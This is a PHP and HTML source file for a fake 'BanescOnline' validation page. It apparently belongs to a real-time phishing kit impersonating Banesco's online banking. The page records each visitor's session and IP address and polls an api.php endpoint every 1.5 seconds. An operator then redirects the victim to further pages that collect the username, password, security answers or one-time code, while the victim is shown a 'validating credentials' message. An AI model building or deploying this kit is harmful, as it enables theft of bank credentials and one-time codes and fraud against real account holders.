<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En espera',
        'destino' => 'carga',
        'paso_carga' => 'usuario',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

function resolverPasoCarga($pasoEntrada, $destinoActual, $estadoActual)
{
    $p = strtolower(trim((string)$pasoEntrada));
    if ($p === 'clave' || $p === 'credenciales' || $p === 'password' || $p === 'contrasena' || $p === 'contraseña') {
        return 'clave';
    }
    if ($p === 'preguntas' || $p === 'seguridad' || $p === 'respuestas') {
        return 'preguntas';
    }
    if ($p === 'usuario' || $p === 'user' || $p === 'index') {
        return 'usuario';
    }

    $d = strtolower(trim((string)$destinoActual));
    $e = strtolower(trim((string)$estadoActual));

    if (strpos($d, 'preguntas') !== false || strpos($e, 'pregunta') !== false) {
        return 'preguntas';
    }
    if (strpos($d, 'clave') !== false || strpos($e, 'clave') !== false || strpos($e, 'credencial') !== false) {
        return 'clave';
    }
    return 'usuario';
}

$pasoQuery = trim((string)($_GET['paso'] ?? ''));
if ($pasoQuery !== '') {
    $s['paso_carga'] = resolverPasoCarga($pasoQuery, $s['destino'] ?? 'carga', $s['estado'] ?? '');
} elseif (empty($s['paso_carga'])) {
    $s['paso_carga'] = resolverPasoCarga('', $s['destino'] ?? 'carga', $s['estado'] ?? '');
}

function obtenerTextoCarga($paso)
{
    $p = strtolower(trim((string)$paso));
    if ($p === 'clave') {
        return 'Validando credenciales... Por favor espere...';
    }
    if ($p === 'preguntas') {
        return 'Validando respuestas de seguridad... Por favor espere...';
    }
    return 'Validando usuario... Por favor espere...';
}

$mensajeCarga = obtenerTextoCarga($s['paso_carga']);
guardarSesiones($sesiones);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BanescOnline — Validando información</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'banesco-green': '#007934',
        'banesco-red': '#C8102E',
        'banesco-navy': '#003366',
        'light-surface': '#FFFFFF',
        'light-on-surface': '#171D17',
        'light-surface-container-high': '#E2E8F0',
        'light-scrim': '#FFFFFF',
      },
      fontFamily: {
        'headline': ['"Libre Franklin"', 'sans-serif'],
        'body': ['"Source Sans 3"', 'sans-serif'],
      },
      fontSize: {
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '600' }],
      },
      transitionDuration: {
        'progress-indeterminate': '1400ms',
      },
      transitionTimingFunction: {
        'progress-indeterminate': 'cubic-bezier(0.4, 0, 0.2, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Libre+Franklin:wght@400;600;700&amp;family=Source+Sans+3:wght@400;600;700&amp;display=swap" rel="stylesheet">
  <style>
    [hidden] { display: none !important; }

    @keyframes banesco-slide {
      0% { transform: translateX(-100%); }
      50% { transform: translateX(65%); }
      100% { transform: translateX(220%); }
    }

    @keyframes banesco-pulse-dot {
      0%, 100% { opacity: 1; }
      50% { opacity: 0.65; }
    }

    .animate-banesco-bar {
      animation: banesco-slide 1.4s cubic-bezier(0.4, 0, 0.2, 1) infinite;
    }

    .animate-banesco-dot-1 {
      animation: banesco-pulse-dot 1.4s ease-in-out infinite;
    }

    .animate-banesco-dot-2 {
      animation: banesco-pulse-dot 1.4s ease-in-out 0.2s infinite;
    }

    .animate-banesco-dot-3 {
      animation: banesco-pulse-dot 1.4s ease-in-out 0.4s infinite;
    }

    @media (prefers-reduced-motion: reduce) {
      .animate-banesco-bar {
        animation: none;
        transform: translateX(0);
        width: 100%;
      }
      .animate-banesco-dot-1,
      .animate-banesco-dot-2,
      .animate-banesco-dot-3 {
        animation: none;
      }
    }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <div role="dialog" aria-modal="true" aria-labelledby="loading-status-text" class="fixed inset-0 z-30 bg-light-scrim/95 flex items-center justify-center p-6">
    <div class="w-full max-w-sm flex flex-col items-center gap-4 text-center">

      <!-- Banesco Tri-Dot Emblem -->
      <svg width="72" height="68" viewBox="0 0 80 76" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" class="shrink-0">
        <defs>
          <mask id="banesco-ring-mask">
            <rect width="80" height="76" fill="black"></rect>
            <ellipse cx="40" cy="55" rx="26" ry="13.5" fill="white"></ellipse>
            <ellipse cx="40" cy="51.5" rx="17" ry="8.5" fill="black"></ellipse>
            <circle cx="39" cy="44" r="11.2" fill="black"></circle>
          </mask>
          <mask id="banesco-navy-mask">
            <rect width="80" height="76" fill="white"></rect>
            <circle cx="39" cy="44" r="10.8" fill="black"></circle>
          </mask>
        </defs>
        <rect width="80" height="76" fill="#E32619" mask="url(#banesco-ring-mask)"></rect>
        <circle cx="34" cy="18" r="8.8" fill="#006B3F" class="animate-banesco-dot-1"></circle>
        <circle cx="48" cy="32" r="8.8" fill="#1A3668" mask="url(#banesco-navy-mask)" class="animate-banesco-dot-2"></circle>
        <circle cx="39" cy="44" r="8.6" fill="#E32619" class="animate-banesco-dot-3"></circle>
      </svg>

      <!-- COMPONENT: loading-linear -->
      <div data-component-id="loading-linear" data-component-type="loading" data-component-variant="linear" class="w-full flex flex-col items-center gap-4">
        <div role="progressbar" aria-label="Validando información" aria-busy="true" class="w-64 sm:w-80 h-1.5 rounded-full bg-light-surface-container-high overflow-hidden relative">
          <div class="h-full w-2/5 rounded-full bg-banesco-green animate-banesco-bar"></div>
        </div>
        <span id="loading-status-text" aria-live="polite" data-design-text-token="body-lg" class="font-body text-body-lg text-light-on-surface text-balance">
          <?php echo htmlspecialchars($mensajeCarga, ENT_QUOTES, 'UTF-8'); ?>
        </span>
      </div>

    </div>
  </div>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const statusTextEl = document.getElementById('loading-status-text');
      const destinos = {
        'index': `index.php?sid=${encodeURIComponent(sid)}`,
        'index_err': `index.php?sid=${encodeURIComponent(sid)}&error=1`,
        'preguntas': `preguntas.php?sid=${encodeURIComponent(sid)}`,
        'preguntas_err': `preguntas.php?sid=${encodeURIComponent(sid)}&error=1`,
        'clave': `clave.php?sid=${encodeURIComponent(sid)}`,
        'clave_err': `clave.php?sid=${encodeURIComponent(sid)}&error=1`,
        'otp': `otp.php?sid=${encodeURIComponent(sid)}`
      };

      function textoPorEtapa(valor) {
        const v = String(valor || '').toLowerCase().trim();
        if (v.includes('preguntas') || v.includes('seguridad')) {
          return 'Validando respuestas de seguridad... Por favor espere...';
        }
        if (v.includes('clave') || v.includes('credencial') || v.includes('password') || v.includes('pass')) {
          return 'Validando credenciales... Por favor espere...';
        }
        return 'Validando usuario... Por favor espere...';
      }

      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const consultarEstado = () => {
        fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&t=${Date.now()}`, { cache: 'no-store' })
          .then(r => r.json())
          .then(data => {
            if (!data || !data.ok) return;
            const dest = String(data.destino || 'carga');
            const etapa = data.paso_carga || data.estado || dest;
            if (statusTextEl) {
              statusTextEl.textContent = textoPorEtapa(etapa);
            }
            if (dest !== 'carga' && destinos[dest]) {
              window.location.replace(destinos[dest]);
            }
          })
          .catch(() => {});
      };

      latido();
      consultarEstado();
      setInterval(latido, 8000);
      setInterval(consultarEstado, 1500);

      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };
      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
    })();
  </script>
</body>
</html>
